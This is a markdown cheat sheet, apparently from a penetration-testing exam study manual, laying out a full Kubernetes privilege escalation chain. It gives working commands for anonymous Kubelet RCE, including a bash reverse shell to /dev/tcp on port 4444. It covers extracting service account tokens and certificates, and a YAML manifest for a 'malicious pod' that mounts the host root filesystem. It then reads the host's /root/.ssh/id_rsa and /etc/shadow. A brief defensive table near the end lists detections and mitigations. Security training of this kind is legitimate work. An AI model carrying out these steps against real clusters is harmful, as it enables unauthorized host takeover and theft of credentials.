# Kubernetes (K8s) Privilege Escalation — Cluster & Host Compromise
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** You have network access to a Kubernetes cluster, anonymous access to the Kubelet API, or shell access to a pod with an overly permissive Service Account.
>
> **FLOW:** ENUMERATE API/KUBELET → IDENTIFY RCE-VULNERABLE PODS → EXTRACT TOKEN/CA → CHECK RBAC PERMISSIONS → DEPLOY HOST-MOUNTED POD → ESCAPE TO HOST
>
> **PRIMARY CHECKS:** `curl -k https://172.16.5.25:6443` → `kubeletctl scan rce` → `kubectl auth can-i --list`
>
> **GOAL:** Escape the container boundary, compromise the underlying host node, or achieve cluster-wide administrative access.

---

## 🎯 OBJECTIVE

Exploit misconfigured Kubernetes components—such as anonymous Kubelet API access, exposed control plane ports, or overly permissive Service Account RBAC—to execute arbitrary commands, extract secrets, and ultimately escape the container to gain root access on the host node or control the entire cluster.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Scan for pods vulnerable to Remote Code Execution via Kubelet
kubeletctl -i --server 172.16.5.200 scan rce

# Check current service account permissions (if inside a pod)
kubectl auth can-i --list
```

## Manual

### Control Plane & Kubelet Port Enumeration
```bash
# Test API Server for anonymous access (Port 6443)
curl -k https://172.16.5.25:6443

# Test Kubelet API for anonymous access (Port 10250)
curl -k https://172.16.5.25:10250/pods | jq .

# Test Read-Only Kubelet API (Port 10255)
curl -k http://172.16.5.25:10255/pods
```

### Pod & Namespace Reconnaissance
```bash
# List all pods and their configurations via Kubelet
kubeletctl -i --server 172.16.5.200 pods

# Check for sensitive data in pod annotations (e.g., last-applied-configuration)
curl -k https://172.16.5.25:10250/pods | jq '.items[].metadata.annotations'
```

> [!CHECK]  
> **Key Ports to Target:**
> - `6443`: API Server (Main entry point)
> - `10250`: Kubelet API (Often misconfigured to allow anonymous auth)
> - `10255`: Read-Only Kubelet API (Information disclosure)
> - `2379/2380`: etcd (If exposed, leads to immediate cluster compromise)
> 
> **Question:** Does the Kubelet API return a `200 OK` with pod data, or does the API server reject `system:anonymous`?

---

# 🧭 02 — DECISION TREE

```text
                     KUBERNETES ACCESS GAINED
                          │
                          ▼
                 Is Kubelet API (10250) anonymous?
                    │           │
                   YES          NO (But inside a pod)
                    │           │
                    ▼           ▼
              List pods &      Extract Service Account 
              scan for RCE     Token & CA Certificate
                    │           │
                    ▼           ▼
              Exec commands    Check RBAC: 
              in vulnerable    kubectl auth can-i --list
              pod                   │
                    │               ▼
                    │         Can we 'create pods'?
                    │               │
                    └───────┬───────┘
                            ▼
                    Deploy malicious pod 
                    with hostPath: /
                            │
                            ▼
                    Access host filesystem 
                    (e.g., /root/.ssh/id_rsa)
                            │
                            ▼
                          ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Kubelet API Anonymous RCE

> [!WHEN]  
> The Kubelet API (port 10250) is exposed and allows unauthenticated requests, and a pod is flagged as vulnerable to RCE.

### CHECK

```bash
# Identify vulnerable pods
kubeletctl -i --server 172.16.5.200 scan rce
```

### EXPLOIT

```bash
# Execute arbitrary commands inside the vulnerable container
kubeletctl -i --server 172.16.5.200 exec "id" -p <pod_name> -c <container_name>

# Example: Spawn a reverse shell (if netcat/bash is available)
kubeletctl -i --server 172.16.5.200 exec "bash -i >& /dev/tcp/172.16.5.200/4444 0>&1" -p <pod_name> -c <container_name>
```

### VERIFY

```bash
# Should return uid=0(root) if the container runs as root
kubeletctl -i --server 172.16.5.200 exec "whoami" -p <pod_name> -c <container_name>
```

---

## Attack Vector 2 — Service Account Token Extraction

> [!WHEN]  
> You have command execution inside a pod (via RCE or other means) and need to pivot to the broader cluster.

### CHECK

```bash
# Verify the presence of the service account token
ls -la /var/run/secrets/kubernetes.io/serviceaccount/
```

### EXPLOIT

```bash
# 1. Extract the JWT token
kubeletctl -i --server 172.16.5.200 exec "cat /var/run/secrets/kubernetes.io/serviceaccount/token" -p <pod_name> -c <container_name> | tee -a k8.token

# 2. Extract the CA certificate
kubeletctl --server 172.16.5.200 exec "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt" -p <pod_name> -c <container_name> | tee -a ca.crt

# 3. Export token for kubectl usage
export token=$(cat k8.token)
```

### VERIFY

```bash
# Test authentication against the API server
kubectl --token=$token --certificate-authority=ca.crt --server=https://<API_SERVER_IP>:6443 get pods
```

---

## Attack Vector 3 — RBAC Abuse & Host Filesystem Escape

> [!WHEN]  
> The extracted Service Account token has permissions to `create` pods, allowing you to deploy a malicious pod that mounts the host's root filesystem.

### CHECK

```bash
# List all permissions granted to the current token
kubectl --token=$token --certificate-authority=ca.crt --server=https://<API_SERVER_IP>:6443 auth can-i --list
```
> [!CHECK]  
> Look for `pods` under Resources with `[create]` under Verbs.

### EXPLOIT

```bash
# 1. Create a malicious pod YAML (privesc.yaml)
cat << 'EOF' > privesc.yaml
apiVersion: v1
kind: Pod
metadata:
  name: privesc
  namespace: default
spec:
  containers:
  - name: privesc
    image: nginx:1.14.2
    volumeMounts:
    - mountPath: /root
      name: mount-root-into-mnt
  volumes:
  - name: mount-root-into-mnt
    hostPath:
       path: /
  automountServiceAccountToken: true
  hostNetwork: true
EOF

# 2. Deploy the malicious pod
kubectl --token=$token --certificate-authority=ca.crt --server=https://<API_SERVER_IP>:6443 apply -f privesc.yaml

# 3. Verify the pod is running
kubectl --token=$token --certificate-authority=ca.crt --server=https://<API_SERVER_IP>:6443 get pods
```

### POST-EXPLOITATION (Host Access)

```bash
# Execute commands against the new pod to read host files
# Example: Extract the host root user's SSH private key
kubeletctl --server 172.16.5.200 exec "cat /root/.ssh/id_rsa" -p privesc -c privesc

# Example: Read the host's /etc/shadow
kubeletctl --server 172.16.5.200 exec "cat /root/etc/shadow" -p privesc -c privesc
```

---

# 🧪 04 — VERIFICATION

After deploying the host-mounted pod:

```bash
# Verify you are reading the HOST's filesystem, not the container's
kubeletctl --server 172.16.5.200 exec "cat /root/etc/hostname" -p privesc -c privesc
```

> [!SUCCESS]  
> Expected: Output matches the underlying worker node's hostname, and you can read sensitive host files like `/root/.ssh/id_rsa` or `/etc/shadow`.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove malicious pods and clean up extracted credentials to maintain operational security and prevent cluster instability.

### Delete Malicious Pod

```bash
kubectl --token=$token --certificate-authority=ca.crt --server=https://<API_SERVER_IP>:6443 delete pod privesc
```

### Remove Local Artifacts

```bash
rm -f k8.token ca.crt privesc.yaml
unset token
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
KUBERNETES ESCALATION
│
├── Kubelet API (10250) anonymous?
│      └── YES → kubeletctl scan rce → exec commands in pod
│
├── Inside a pod with Service Account?
│      └── YES → Extract token & ca.crt
│
├── Token has 'create pods' permission?
│      └── YES → Deploy pod with hostPath: /
│
├── Pod deployed successfully?
│      └── YES → kubeletctl exec "cat /root/.ssh/id_rsa" -p privesc
│
└── Host filesystem accessed?
       └── YES → Pivot to host root → Clean up pod
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Test API Server anon access|`curl -k https://172.16.5.25:6443`|
|List pods via Kubelet|`kubeletctl -i --server 172.16.5.25 pods`|
|Scan for RCE via Kubelet|`kubeletctl -i --server 172.16.5.25 scan rce`|
|Exec command in pod|`kubeletctl -i --server 172.16.5.25 exec "<CMD>" -p <pod> -c <container>`|
|Extract SA Token|`kubeletctl -i --server 172.16.5.25 exec "cat /var/run/secrets/kubernetes.io/serviceaccount/token" -p <pod> -c <container>`|
|Extract CA Cert|`kubeletctl --server 172.16.5.25 exec "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt" -p <pod> -c <container>`|
|Check RBAC permissions|`kubectl --token=$token --certificate-authority=ca.crt --server=https://172.16.5.25:6443 auth can-i --list`|
|Deploy malicious pod|`kubectl --token=$token --certificate-authority=ca.crt --server=https://172.16.5.25:6443 apply -f privesc.yaml`|
|Delete malicious pod|`kubectl ... delete pod privesc`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Anonymous Kubelet Access|Audit logs showing unauthenticated requests to port 10250|Set `--anonymous-auth=false` on the Kubelet|
|Overly Permissive RBAC|Alerts on `create pods` or `create pods/exec` by non-admin SAs|Enforce least privilege; use tools like RBAC Lookup or Ketall to audit|
|Host Path Mount Abuse|Admission controller rejections or alerts on `hostPath` volumes|Deploy OPA Gatekeeper or Kyverno to block `hostPath` mounts and `hostNetwork: true`|
|etcd Exposure|Network traffic to ports 2379/2380 from unauthorized IPs|Restrict etcd access to Control Plane nodes only; enable mTLS|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "Kubernetes is running."**
> 
> The vulnerability is **the combination of anonymous API access, overly permissive Service Account tokens, and the lack of admission controls preventing containers from mounting the host filesystem.**

> [!TLDR]  
> **1. Enumerate Kubelet/API → 2. Find RCE or extract SA Token → 3. Check `auth can-i --list` → 4. If `create pods` is allowed, deploy `hostPath: /` pod → 5. Access host root → 6. Clean up.**

> [!WARNING]  
> **Always verify the API server IP and port.** When using `kubectl` with an extracted token, ensure you are targeting the correct Control Plane endpoint (`https://172.16.5.25:6443`), not the worker node's Kubelet port.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

